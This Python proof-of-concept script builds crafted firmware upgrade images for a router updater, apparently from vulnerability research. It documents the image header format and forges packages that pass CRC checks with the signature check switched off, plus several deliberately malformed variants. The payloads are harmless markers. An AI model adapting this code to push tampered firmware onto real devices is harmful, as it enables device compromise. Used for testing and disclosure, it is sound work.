#!/usr/bin/env python3
"""Build minimal crafted upgrade packages for the Enfortech Router AX3000 (luofu) updater.

Usage: make_poc_images.py <official_firmware.bin> <out_dir> [<rootfs>/usr/lib/libhi_encrypt.so]

The official image layout (verified on the B13-25 sample):
  0x000..0x5B7  vendor header (magic ".2Tvax3000", board "luofu" @0x94, chip "ctc" @0xA4)
  +0xE4         u8  signature flag (0 = no signature check, 1 = RSA-3072/SHA-256 check)
  +0xEC         u32 BE section count; +0xF0 section table, 0x4C bytes each
                {u32 BE type; u32 BE offset; u32 BE length; char name[0x30]}
  +0x5B0        u32 BE package length (header + sections + 4-byte CRC32, or + 0x180 signature)
  +0x5B4        u32 BE header CRC32 (reflected, init 0xFFFFFFFF, NO final xor, over hdr[0..0x5B4))
  flag=0: last 4 bytes of the package = standard CRC32 (zlib) of package[0 .. len-4)
  flag=1: last 0x180 bytes of the package = RSA signature, no trailing CRC

Outputs (all derived from the real header of the official image, only the two
section payloads are replaced by harmless marker patterns):
  poc_flag0_tampered.bin  flag=0, marker payloads, valid header CRC + valid package CRC
  poc_flag0_badcrc.bin    same, but the trailing package CRC is deliberately wrong
  poc_flag1_badsig.bin    flag=1, marker payloads, 0x180 bytes of 0x41 as "signature"
  poc_flag1_wrongsig.bin  flag=1, marker payloads, a well-formed RSA-3072 PKCS#1 v1.5 signature
                          (made with the vendor's embedded public key) over a different SHA-256
                          digest -- only produced when libhi_encrypt.so is given as 3rd argument
  poc_flag0_tampered_full.bin
                          the complete official package with two 64-byte markers patched
                          into the kernel and rootfs payloads (header unchanged, flag=0,
                          only the trailing package CRC32 recomputed)
"""
import struct, sys, zlib

HDR = 0x5B8
SEC = 0x4C
KERNEL_MARK = b"ATTACKER-CONTROLLED-KERNEL-PAYLOAD "
ROOTFS_MARK = b"ATTACKER-CONTROLLED-ROOTFS-PAYLOAD "


def header_crc(data):
    crc = 0xFFFFFFFF
    for b in data:
        crc ^= b
        for _ in range(8):
            crc = (crc >> 1) ^ (0xEDB88320 if crc & 1 else 0)
    return crc & 0xFFFFFFFF


def build(hdr, flag, bad_crc=False):
    h = bytearray(hdr[:HDR])
    klen = rlen = 0x1000
    koff = HDR
    roff = koff + klen
    tail = 4 if flag == 0 else 0x180
    pkg_len = roff + rlen + tail
    n = struct.unpack(">I", h[0xEC:0xF0])[0]
    assert n == 2, "expected 2 sections in the official header"
    struct.pack_into(">III", h, 0xF0, 0x20002, koff, klen)
    struct.pack_into(">III", h, 0xF0 + SEC, 0x20003, roff, rlen)
    h[0xE4] = flag
    struct.pack_into(">I", h, 0x5B0, pkg_len)
    struct.pack_into(">I", h, 0x5B4, header_crc(h[:0x5B4]))
    body = h + (KERNEL_MARK * (klen // len(KERNEL_MARK) + 1))[:klen] \
             + (ROOTFS_MARK * (rlen // len(ROOTFS_MARK) + 1))[:rlen]
    if flag == 0:
        crc = zlib.crc32(body) & 0xFFFFFFFF
        if bad_crc:
            crc ^= 1
        return body + struct.pack("<I", crc)
    return body + b"A" * 0x180


def build_full(data):
    pkg_len = struct.unpack(">I", data[0x5B0:0x5B4])[0]
    img = bytearray(data[:pkg_len])
    n = struct.unpack(">I", img[0xEC:0xF0])[0]
    assert n == 2
    _, koff, klen = struct.unpack(">III", img[0xF0:0xF0 + 12])
    _, roff, rlen = struct.unpack(">III", img[0xF0 + SEC:0xF0 + SEC + 12])
    assert img[0xE4] == 0
    img[koff + 0x100000:koff + 0x100000 + len(KERNEL_MARK)] = KERNEL_MARK
    img[roff + 0x100000:roff + 0x100000 + len(ROOTFS_MARK)] = ROOTFS_MARK
    struct.pack_into("<I", img, pkg_len - 4, zlib.crc32(bytes(img[:pkg_len - 4])) & 0xFFFFFFFF)
    return bytes(img)


def rsa_pub_from_pem(pem):
    import base64
    der = base64.b64decode("".join(l for l in pem.decode().splitlines() if "-----" not in l))
    def rd_len(b, i):
        ln = b[i]; i += 1
        if ln & 0x80:
            n = ln & 0x7f; ln = int.from_bytes(b[i:i + n], "big"); i += n
        return ln, i
    def rd_int(b, i):
        assert b[i] == 2, "expected INTEGER"
        ln, i = rd_len(b, i + 1)
        return int.from_bytes(b[i:i + ln], "big"), i + ln
    assert der[0] == 0x30
    _, i = rd_len(der, 1)
    n, i = rd_int(der, i)
    e, i = rd_int(der, i)
    return n, e


def pkcs1_sig(n, e, digest, size=384):
    t = bytes.fromhex("3031300d060960864801650304020105000420") + digest   # DigestInfo(SHA-256)
    ps = b"\xff" * (size - len(t) - 3)
    m = int.from_bytes(b"\x00\x01" + ps + b"\x00" + t, "big")
    return pow(m, e, n).to_bytes(size, "big")


def main():
    src, out = sys.argv[1], sys.argv[2]
    with open(src, "rb") as f:
        hdr = f.read(HDR)
        f.seek(0)
        full = build_full(f.read())
    assert hdr[:10] == b"\x102Tvax3000" and hdr[0x94:0x99] == b"luofu", "not the expected firmware header"
    for name, flag, bad in (("poc_flag0_tampered.bin", 0, False),
                            ("poc_flag0_badcrc.bin", 0, True),
                            ("poc_flag1_badsig.bin", 1, False)):
        img = build(hdr, flag, bad)
        with open(f"{out}/{name}", "wb") as f:
            f.write(img)
        print(f"{name}: {len(img)} bytes, flag={flag}, bad_crc={bad}")
    if len(sys.argv) > 3:
        import hashlib
        blob = open(sys.argv[3], "rb").read()
        k = blob.index(b"-----BEGIN RSA PUBLIC KEY-----")
        e = blob.index(b"-----END RSA PUBLIC KEY-----") + len(b"-----END RSA PUBLIC KEY-----")
        n, e_pub = rsa_pub_from_pem(blob[k:e])
        assert n.bit_length() == 3072
        sig = pkcs1_sig(n, e_pub, hashlib.sha256(b"some other image").digest())
        img = bytearray(build(hdr, 1))
        img[-0x180:] = sig
        with open(f"{out}/poc_flag1_wrongsig.bin", "wb") as f:
            f.write(bytes(img))
        print("poc_flag1_wrongsig.bin: %d bytes, flag=1, RSA-3072 signature over a different digest" % len(img))
    with open(f"{out}/poc_flag0_tampered_full.bin", "wb") as f:
        f.write(full)
    print(f"poc_flag0_tampered_full.bin: {len(full)} bytes, flag=0, official sections with patched payloads")


if __name__ == "__main__":
    main()
